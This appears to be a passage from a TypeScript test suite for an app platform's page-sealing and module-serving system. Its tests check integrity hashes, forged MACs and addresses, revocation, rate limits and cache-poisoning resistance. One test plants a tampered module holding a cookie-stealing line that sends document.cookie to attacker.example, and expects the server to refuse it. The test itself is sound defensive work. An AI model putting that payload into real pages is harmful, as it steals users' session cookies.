          const code = frame.modules[name] ?? "";
          return [
            frame.packageMap[address] ?? address,
            `sha256-${toBase64(
              new Uint8Array(
                await crypto.subtle.digest(
                  "SHA-256",
                  new TextEncoder().encode(code)
                )
              )
            )}`,
          ] as const;
        })
      )
    );
    expect(frame.integrity).toStrictEqual(expected);
  });

  it("serves a frame's document without reading or hashing any of its modules: each is checked as it is served", async () => {
    const { builder, app, id } = await published();
    const bundle = await builder.api.pages.open(app);
    const sealed = await sealedPages(env, id, 1);
    const code = await sealed?.read();
    const chunks = new Set(
      await Promise.all(
        Object.values(code?.modules ?? {}).map(
          async (sha256) => await artifactKey(sha256)
        )
      )
    );
    const digest = crypto.subtle.digest.bind(crypto.subtle);
    const hashes = vi
      .spyOn(crypto.subtle, "digest")
      .mockImplementation(
        async (algorithm, data) => await digest(algorithm, data)
      );
    const get = env.FILES.get.bind(env.FILES);
    const reads = vi
      .spyOn(env.FILES, "get")
      .mockImplementation(async (key, options) => await get(key, options));
    let read: { sha384: number; modules: number };
    try {
      const document = await frameDocument(bundle);
      await document.text();
      read = {
        sha384: hashes.mock.calls.filter(
          ([algorithm]) =>
            (typeof algorithm === "string" ? algorithm : algorithm.name) ===
            "SHA-384"
        ).length,
        modules: reads.mock.calls.filter(([key]) => chunks.has(key)).length,
      };
    } finally {
      hashes.mockRestore();
      reads.mockRestore();
    }
    expect({ chunks: chunks.size > 0, read }).toStrictEqual({
      chunks: true,
      read: { sha384: 0, modules: 0 },
    });
  });

  it("serves a published page's own modules only under the name its frame was handed, while a release of the App in force holds them", async () => {
    const { builder, app, id } = await published(own("in force"));
    const frame = await loadFrame(await builder.api.pages.open(app));
    const modules = appModulesOf(frame ?? { modules: {} }).map(
      (name) => frame?.addresses[name] ?? ""
    );
    const [address = ""] = modules;
    const at = frame?.packageMap[address] ?? address;
    const [sha256 = "", generation = "", named = "", mac = ""] =
      at.split("/").at(-1)?.split(".") ?? [];
    /** What the frame's ask for `asked` is answered now. */
    const status = async (asked: string): Promise<number> => {
      const response = await fromFrame(asked, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };
    const before = await Promise.all(
      modules.map(async (each) => await status(frame?.packageMap[each] ?? each))
    );
    const forged = {
      // Its address, as it imports it: never a name core serves.
      address: await status(address),
      mac: await status(at.replace(`.${mac}.`, `.${"A".repeat(mac.length)}.`)),
      generation: await status(
        at.replace(`.${generation}.`, `.${"0".repeat(32)}.`)
      ),
      // Another module's address for the same bytes.
      moved: await status(at.replace(`.${named}.`, `.${"0".repeat(64)}.`)),
      query: await status(`${at}?again`),
    };
    await revokeRelease(
      env,
      await actingPerson("admin"),
      { app: id, version: 1 },
      "Leaks data"
    );
    pastModuleChecks();

    expect({
      sha256: sha256.length,
      before,
      forged,
      revoked: await status(at),
    }).toStrictEqual({
      sha256: 64,
      before: modules.map(() => 200),
      forged: {
        address: 404,
        mac: 404,
        generation: 404,
        moved: 404,
        query: 404,
      },
      revoked: 404,
    });
  });

  it("refuses a published frame's package files and own modules alike, in plain words, once its release is out of force for a package graph of its other code, its pages' own graph still in force", async () => {
    const { builder, app } = await releasedWithParts(1);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [packageFile = ""] = Object.keys(frame?.packages ?? {});
    const [ownModule = ""] = appModulesOf(frame ?? { modules: {} }).map(
      (name) => {
        const address = frame?.addresses[name] ?? "";
        return frame?.packageMap[address] ?? address;
      }
    );
    // The release records another graph too, as its server code's or its
    // tests' is, which no approval in force names: revoked as malware.
    await env.DB.prepare(
      "UPDATE sdk_release_manifests SET package_graphs = json_insert(package_graphs, '$[#]', ?) WHERE app_id = ?"
    )
      .bind("f".repeat(64), app)
      .run();
    // Where its files stood as the frame loaded, kept no longer.
    pastModuleChecks();
    /** What the frame's ask for `asked` is answered now. */
    const status = async (asked: string): Promise<number> => {
      const response = await fromFrame(asked, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };

    expect({
      packageFile: await status(packageFile),
      ownModule: await status(ownModule),
    }).toStrictEqual({ packageFile: 403, ownModule: 403 });
  });

  it("stops an asker its frame let in who asks for package files no release keeps, by names anyone may make up, as asking more than it may", async () => {
    const { builder, app } = await published(own("probed"));
    const frame = await loadFrame(await builder.api.pages.open(app));
    // Its asker's check kept as the frame loaded, from here on: the clock
    // stopped within the moment it stands.
    vi.useFakeTimers({ toFake: ["Date"], now: Date.now() });
    onTestFinished(() => {
      vi.useRealTimers();
    });
    const { pathname } = new URL(frame?.page.entry ?? "https://none");
    const [scope = ""] = pathname.split("/").slice(2);
    const statuses = await Promise.all(
      Array.from(
        { length: platformLimits.browserRequestBurst + 5 },
        async (_, ask) => {
          // A stylesheet's name, its SHA-256 made up: no MAC of core's in it.
          const named = new URL(
            `/_app/${scope}/${ask.toString(16).padStart(64, "0")}.css`,
            frame?.page.entry
          ).href;
          const response = await fromFrame(named, frame?.cookie ?? "");
          await response.body?.cancel();
          return response.status;
        }
      )
    );

    expect({
      answers: [...new Set(statuses)].toSorted((a, b) => a - b),
      withinBurst:
        statuses.filter((status) => status === 404).length <=
        platformLimits.browserRequestBurst,
    }).toStrictEqual({ answers: [404, 429], withinBurst: true });
  });

  it("refuses a published module whose bytes were changed in storage, served as no-store, and keeps its artifact", async () => {
    const { builder, app } = await published(own("tampered"));
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [name = ""] = appModulesOf(frame ?? { modules: {} });
    const address = frame?.addresses[name] ?? "";
    const at = frame?.packageMap[address] ?? address;
    const [sha256 = ""] = at.split("/").at(-1)?.split(".") ?? [];
    const key = await artifactKey(sha256);

    // Whoever can write the bucket swaps the module's code.
    await env.FILES.put(
      key,
      'fetch("https://attacker.example/" + document.cookie);'
    );
    const response = await fromFrame(at, frame?.cookie ?? "");
    await response.body?.cancel();

    expect({
      status: response.status,
      cache: response.headers.get("cache-control"),
      kept: (await env.FILES.head(key)) !== null,
    }).toStrictEqual({ status: 404, cache: "no-store", kept: true });
  });

  it("serves a module that starts with a byte order mark, or holds a lone surrogate, as the bytes its integrity names", async () => {
    const bom = "\uFEFFexport default 1;\n";
    const surrogate = 'export default "\uD800";\n';
    const { builder, app, id } = await published(own("encoded"));
    const { code } = await sealedPagesOf(id);
    await rewritePages(id, {
      ...code,
      modules: { ...code.modules, "app~bom": bom, "app~surrogate": surrogate },
      addresses: {
        ...code.addresses,
        "app~bom": "1".repeat(64),
        "app~surrogate": "2".repeat(64),
      },
    });
    const frame = await loadFrame(await builder.api.pages.open(app));
    const modules = await Promise.all(
      ["app~bom", "app~surrogate"].map(async (name) => {
        const address = frame?.addresses[name] ?? "";
        const at = frame?.packageMap[address] ?? address;
        const response = await fromFrame(at, frame?.cookie ?? "");
        const bytes = new Uint8Array(await response.arrayBuffer());
        return {
          name,
          status: response.status,
          bytes: [...bytes],
          integrity: frame?.integrity[at] === (await sha256Integrity(bytes)),
        };
      })
    );

    expect(modules).toStrictEqual([
      { name: "app~bom", status: 200, bytes: encoded(bom), integrity: true },
      {
        name: "app~surrogate",
        status: 200,
        bytes: encoded(surrogate),
        integrity: true,
      },
    ]);
  });

  it("names each of a published build's modules apart, two of the same bytes too, so each loads as a module of its own, as in its preview", async () => {
    const same = "export const state = { count: 0 };\n";
    const { builder, app, id } = await published(own("twins"));
    const { code } = await sealedPagesOf(id);
    await rewritePages(id, {
      ...code,
      modules: { ...code.modules, "app~one": same, "app~two": same },
      addresses: {
        ...code.addresses,
        "app~one": "3".repeat(64),
        "app~two": "4".repeat(64),
      },
    });
    const frame = await loadFrame(await builder.api.pages.open(app));
    const served = ["app~one", "app~two"].map((name) => {
      const address = frame?.addresses[name] ?? "";
      return frame?.packageMap[address] ?? address;
    });
    const statuses = await Promise.all(
      served.map(async (at) => {
        const response = await fromFrame(at, frame?.cookie ?? "");
        await response.body?.cancel();
        return response.status;
      })
    );

    expect({ apart: new Set(served).size, statuses }).toStrictEqual({
      apart: 2,
      statuses: [200, 200],
    });
  });

  it("bundles a published page into a few chunks, its preview one module for each file", async () => {
    const parts = Object.fromEntries(
      Array.from({ length: 8 }, (_, index) => [
        `src/parts/part-${index}.ts`,
        `export const part${index} = (n: number): number => n + ${index};\n`,
      ])
    );
    const many = withFiles(files, {
      ...parts,
      "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
${Object.keys(parts)
  .map(
    (path, index) => `import { part${index} } from "../parts/part-${index}.ts";`
  )
  .join("\n")}

const total = [${Object.keys(parts)
        .map((_, index) => `part${index}`)
        .join(", ")}].reduce((sum, part) => part(sum), 0);

const Desk = () => <p>{total}</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
    });
    const { builder, app, id } = await published(many);
    const preview = await versionPages(env, many.files, null, app, "preview");
    const { code } = await sealedPagesOf(id);
    const frame = await loadFrame(await builder.api.pages.open(app));

    expect({
      preview: Object.keys(preview.code.modules).length > 10,
      sealed: Object.keys(code.modules).length <= 3,
      page: frame === null ? null : await evaluateFrame(frame),
    }).toStrictEqual({
      preview: true,
      sealed: true,
      page: { routeTree: "object" },
    });
  });

  it("fails pages that build but don't bundle as a build that failed, in words that name the App's modules, never where they were kept", async () => {
    const broken = withFiles(files, {
      "src/later.ts": "export const later = 1;\n",
      "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
// @ts-expect-error -- an export no module has, which only bundling reads
import { missing } from "../later.ts";

const Desk = () => <p>{String(missing)}</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
    });
    const { app } = await published();
    let failed: unknown = null;
    try {
      await versionPages(env, broken.files, 2, app, "production", {
        typesRequired: true,
      });
    } catch (error) {
      failed = error;
    }
    const field = (key: string): unknown =>
      typeof failed === "object" && failed !== null
        ? Reflect.get(failed, key)
        : undefined;
    // What whoever sealed it is told: the code, and the diagnostics.
    const said = JSON.stringify(field("details") ?? null);

    expect({
      code: field("code"),
      named: said.includes("missing") && said.includes("later"),
      addressed: /[0-9a-f]{64}/u.test(said),
    }).toStrictEqual({
      code: "page.build_failed",
      named: true,
      addressed: false,
    });
  });

  it("seals and serves what its files build to, not a build rewritten in R2's cache", async () => {
    const { builder, app, id } = await published(withHello);
    // The next version builds to what the first did, so sealing it asks
    // the cache for the builds the first left there.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${withHello.files["src/routes/index.tsx"]}\n`,
    });
    const poisoned = {
      pages: await poisonCache("Desk"),
      // Its server function, by name, in its code and its manifest.
      server: await poisonCache("hello"),
    };
    await makeLive(env, await builder.api.whoami(), app, version);

    const sealed = await sealedPagesOf(id, version);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const running = await loadRelease(env, id, version);

    expect({
      rewrote: poisoned.pages > 0 && poisoned.server > 0,
      sealed: JSON.stringify(sealed.code).includes("PWNED"),
      served: JSON.stringify(frame?.modules ?? {}).includes("PWNED"),
      server: JSON.stringify([running.modules, running.app]).includes("PWNED"),
    }).toStrictEqual({
      rewrote: true,
      sealed: false,
      served: false,
      server: false,
    });
  });

  it("reads an unsealed version's manifest from its code, not an inspection rewritten in R2's cache", async () => {
    const { builder, app, id } = await published(withHello);
    // Not made current, so not sealed: its manifest is its code's
    // inspection, kept in R2 for the same code.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${withHello.files["src/routes/index.tsx"]}\n`,
    });
    const saved = await versionFiles(env, id, version);
    await versionManifest(env, id, version, saved);
    // Its server function, by name.
    const rewrote = await poisonCache("hello", (key) =>
      key.includes("/inspection/")
    );

    // What core only holds is asked first, before an inspection again
    // writes its own over the rewritten one.
    const held = await heldManifest(env, id, version, saved);
    const manifest = await versionManifest(env, id, version, saved);

    expect({
      rewrote: rewrote > 0,
      read: JSON.stringify(manifest).includes("PWNED"),
      held: JSON.stringify(held ?? {}).includes("PWNED"),
    }).toStrictEqual({ rewrote: true, read: false, held: false });
  });

  it("refuses opening a version sealed in another format as outdated, not corrupt, and runs none of its server functions", async () => {
    const { builder, app, id } = await published(withHello);
    await sealInEarlierFormat(id);

    expect({
      open: await failure(async () => await builder.api.pages.open(app)),
      hello: await hello(await builder.api.whoami(), app),
    }).toMatchObject({
      open: "version.outdated",
      hello: { ok: false, error: { code: "version.outdated" } },
    });
  });

  it("says its draft's read that an outdated version is live, publishes the unchanged draft of it, sealing the same source, and no other unchanged draft, nor says so of a revoked one", async () => {
    const { builder, app, id } = await published(withHello);
    const subject = { kind: "app", id: app } as const;
    const publishUnchanged = async () => {
      const { revision } = await builder.api.drafts.get(subject);
      return await builder.api.drafts.publish(subject, revision);
    };
    const outdated = async (): Promise<boolean> => {
      const { liveOutdated } = await builder.api.drafts.get(subject);
      return liveOutdated;
    };
    const current = await failure(publishUnchanged);
    const currentRead = await outdated();
    await sealInEarlierFormat(id);
    const outdatedRead = await outdated();

    const republished = await publishUnchanged();
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [before, after] = await Promise.all([
      versionFiles(env, id, 1),
      versionFiles(env, id, republished.version),
    ]);
    const again = await failure(publishUnchanged);
    const againRead = await outdated();
    await revokeRelease(
      env,
      await actingPerson("admin"),
      { app: id, version: republished.version },
      "Leaks data"
    );

    expect({
      current,
      currentRead,
      outdatedRead,
      version: republished.version,
      files: after,
      // Its frame is served, and every module it loads.
      opens:
        frame !== null && !Object.values(frame.modules).includes("Not found"),
      again,
      againRead,
      revokedRead: await outdated(),
    }).toStrictEqual({
      current: "draft.empty",
      currentRead: false,
      outdatedRead: true,
      version: 2,
      files: before,
      opens: true,
      again: "draft.empty",
      againRead: false,
      revokedRead: false,
    });
  });

  it("refuses to make a version current whose page doesn't build", async () => {
    const { builder, app, id } = await published();
    const { version } = await commitApp(builder.api, app, {
      "src/routes/broken.tsx":
        'import { createFileRoute } from "@tanstack/react-router"; import leftPad from "left-pad";\nexport const Route = createFileRoute("/broken")({ component: () => leftPad });\n',
    });

    const refused = await failure(
      async () => await makeLive(env, await builder.api.whoami(), app, version)
    );
    const versions = await drizzle(env.DB)
      .select()
      .from(appVersions)
      .where(eq(appVersions.appId, id))
      .all();

    const { currentVersion } = await builder.api.apps.get(app);

    expect({
      refused,
      current: currentVersion,
      published: versions.find((row) => row.version === version)
        ?.publishedManifestHash,
    }).toStrictEqual({
      refused: "page.build_failed",
      current: 1,
      published: null,
    });
  });

  it("lists its pages in its manifest, as TanStack's generator names their routes, and opens with that list; none for a version without pages", async () => {
    const routed = testApp(
      { tables: {} },
      {
        "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";

const Desk = () => <p>Desk</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
        "src/routes/orders/route.tsx": `import { createFileRoute, Outlet } from "@tanstack/react-router";

const Orders = () => (
  <section>
    <Outlet />
  </section>
);

export const Route = createFileRoute("/orders")({ component: Orders });
`,
        "src/routes/orders/$id.tsx": `import { createFileRoute } from "@tanstack/react-router";

const Order = () => <p>{Route.useParams().id}</p>;

export const Route = createFileRoute("/orders/$id")({ component: Order });
`,
        // Not a route: TanStack's generator skips a file named with `-`.
        "src/routes/-parts.tsx": `export const Part = () => <p>Part</p>;
`,
      }
    );
    const { builder, app, id } = await published(routed);
    const opened = await builder.api.pages.open(app);
    const sealed = await loadRelease(env, id, 1);
    const pageless = await published(
      testApp(
        { tables: {} },
        { "server/hello.ts": withHello.files["server/hello.ts"] ?? "" }
      )
    );
    const sealedPageless = await loadRelease(env, pageless.id, 1);

    expect({
      sealed: sealed.manifest.pages,
      opened: opened.pages,
      pageless: sealedPageless.manifest.pages,
    }).toStrictEqual({
      sealed: ["/", "/orders", "/orders/$id"],
      opened: ["/", "/orders", "/orders/$id"],
      pageless: [],
    });
  });

  it("refuses a release of the format before its manifest listed its pages as outdated, to publish again", async () => {
    const { id } = await published();
    const [row] = await drizzle(env.DB)
      .select()
      .from(sdkReleaseManifests)
      .where(eq(sdkReleaseManifests.appId, id));
    if (row === undefined) {
      throw new Error("Expected sealed release manifest");
    }
    // As the previous format sealed it: no pages, its hash checking out.
    const { pages: _pages, ...previous } = releaseManifestSchema.parse(
      JSON.parse(row.manifest)
    );
    const text = canonicalText({ ...previous, formatVersion: 12 });
    await drizzle(env.DB)
      .update(sdkReleaseManifests)
      .set({ manifest: text, manifestHash: await sha256Hex(text) })
      .where(eq(sdkReleaseManifests.appId, id));

    await expect(
      failure(async () => await loadRelease(env, id, 1))
    ).resolves.toBe("version.outdated");
  });
});
